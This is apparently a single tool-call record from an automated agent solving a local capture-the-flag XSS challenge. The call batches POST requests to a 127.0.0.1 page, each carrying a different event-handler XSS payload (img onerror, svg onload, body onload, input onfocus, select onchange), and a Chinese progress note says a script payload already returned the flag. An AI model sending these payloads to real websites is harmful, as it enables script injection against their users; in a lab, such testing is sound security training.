# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 

## Params

```json
{"@action":"tool_compose","identifier":"batch_xss_vectors_2_6","next_movements":[{"content":"9个payload递进式测试中，payload1已确认script未被过滤且获取到flag","id":"script_event_vector_test","op":"doing"}],"tool_compose_payload":"[{\"call_id\":\"xss_img_onerror\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST solution=\u003cimg src=x onerror=alert('XSS')\u003e 测试onerror事件属性是否被过滤\",\"params\":{\"url\":\"http://127.0.0.1:32856/page\",\"method\":\"POST\",\"post-params\":\"solution=\u003cimg src=x onerror=alert('XSS')\u003e\",\"keyword\":\"XSS\",\"timeout\":10},\"depends_on\":[]},{\"call_id\":\"xss_svg_onload\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST solution=\u003csvg onload=alert('XSS')\u003e 测试svg onload是否被过滤\",\"params\":{\"url\":\"http://127.0.0.1:32856/page\",\"method\":\"POST\",\"post-params\":\"solution=\u003csvg onload=alert('XSS')\u003e\",\"keyword\":\"XSS\",\"timeout\":10},\"depends_on\":[]},{\"call_id\":\"xss_body_onload\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST solution=\u003cbody onload=alert('XSS')\u003e 测试body onload是否被过滤\",\"params\":{\"url\":\"http://127.0.0.1:32856/page\",\"method\":\"POST\",\"post-params\":\"solution=\u003cbody onload=alert('XSS')\u003e\",\"keyword\":\"XSS\",\"timeout\":10},\"depends_on\":[]},{\"call_id\":\"xss_input_onfocus\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST solution=\u003cinput onfocus=alert('XSS') autofocus\u003e 测试input onfocus是否被过滤\",\"params\":{\"url\":\"http://127.0.0.1:32856/page\",\"method\":\"POST\",\"post-params\":\"solution=\u003cinput onfocus=alert('XSS') autofocus\u003e\",\"keyword\":\"XSS\",\"timeout\":10},\"depends_on\":[]},{\"call_id\":\"xss_select_onchange\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST solution=\u003cselect onchange=alert('XSS')\u003e\u003coption\u003e1\u003c/option\u003e\u003c/select\u003e 测试select onchange是否被过滤\",\"params\":{\"url\":\"http://127.0.0.1:32856/page\",\"method\":\"POST\",\"post-params\":\"solution=\u003cselect onchange=alert('XSS')\u003e\u003coption\u003e1\u003c/option\u003e\u003c/select\u003e\",\"keyword\":\"XSS\",\"timeout\":10},\"depends_on\":[]}]"}
```

